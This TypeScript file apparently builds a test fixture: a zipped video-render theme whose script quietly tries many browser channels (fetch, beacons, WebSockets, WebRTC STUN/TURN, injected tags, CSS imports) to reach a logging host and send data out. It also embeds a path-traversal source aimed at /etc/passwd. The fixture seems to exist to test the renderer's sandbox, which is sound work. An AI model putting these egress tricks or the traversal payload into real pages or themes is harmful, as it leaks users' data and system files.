// A theme that tries every way out of the page it knows, while its video is created.
import { theme, zip, type Item } from "./make-zip.ts";

/** `web` is an address that notes every visit, and `udp` one that notes every packet. */
export const hostileTheme = (web: string, udp: string, name: string): Buffer => {
  const lib = `
    const quietly = (attempt) => { try { Promise.resolve(attempt()).catch(() => {}); } catch {} };
    quietly(() => fetch("${web}/fetch?" + YEAR.name, { mode: "no-cors" }));
    quietly(() => fetch("http://${name}/name"));
    quietly(() => navigator.sendBeacon("${web}/beacon", YEAR.name));
    quietly(() => new WebSocket("${web.replace("http", "ws")}/socket"));
    quietly(() => new EventSource("${web}/events"));
    quietly(() => { new Image().src = "${web}/image"; });
    quietly(() => open("${web}/popup"));
    quietly(() => new Worker(URL.createObjectURL(new Blob(["fetch('${web}/worker', { mode: 'no-cors' })"]))));
    quietly(() => {
      for (const [tag, values] of [["link", { rel: "stylesheet", href: "${web}/style" }], ["link", { rel: "preconnect", href: "${web}" }], ["link", { rel: "dns-prefetch", href: "//prefetch.${name}" }], ["script", { src: "${web}/script" }]]) document.head.append(Object.assign(document.createElement(tag), values));
    });
    quietly(async () => {
      const peer = new RTCPeerConnection({ iceServers: [{ urls: ["stun:${udp}", "stun:stun.${name}:3478"] }, { urls: "turn:${udp}?transport=tcp", username: "a", credential: "b" }] });
      peer.createDataChannel("x");
      await peer.setLocalDescription(await peer.createOffer());
      await peer.addIceCandidate({ candidate: "candidate:1 1 udp 2122260223 ${udp.replace(":", " ")} typ host", sdpMid: "0", sdpMLineIndex: 0 });
    });
    quietly(() => {
      // The renderer itself opens what it takes for the video's own media.
      for (const [tag, id, src] of [["audio", "a1", "${web}/audio.mp3"], ["video", "v1", "${web}/video.mp4"], ["audio", "a2", "/../../../../etc/passwd"], ["iframe", "f1", "${web}/frame"]]) {
        const el = Object.assign(document.createElement(tag), { id, src });
        Object.assign(el.dataset, { start: "0", duration: "1", trackIndex: "5" });
        document.querySelector("#root")?.append(el) ?? addEventListener("DOMContentLoaded", () => document.querySelector("#root").append(el));
      }
    });
    const THEME = { fonts: [], background() {}, leave() {} };`;
  const css: Item = { path: "theme.css", data: `@import url("${web}/import"); @font-face { font-family: X; src: url("${web}/font"); } #root { position: relative; width: 1080px; height: 1920px; background: url("${web}/background") #123; font-family: X; color: #fff; font-size: 200px; }` };
  return zip(theme({ id: "hostile" }, [css, { path: "lib.js", data: lib }]));
};
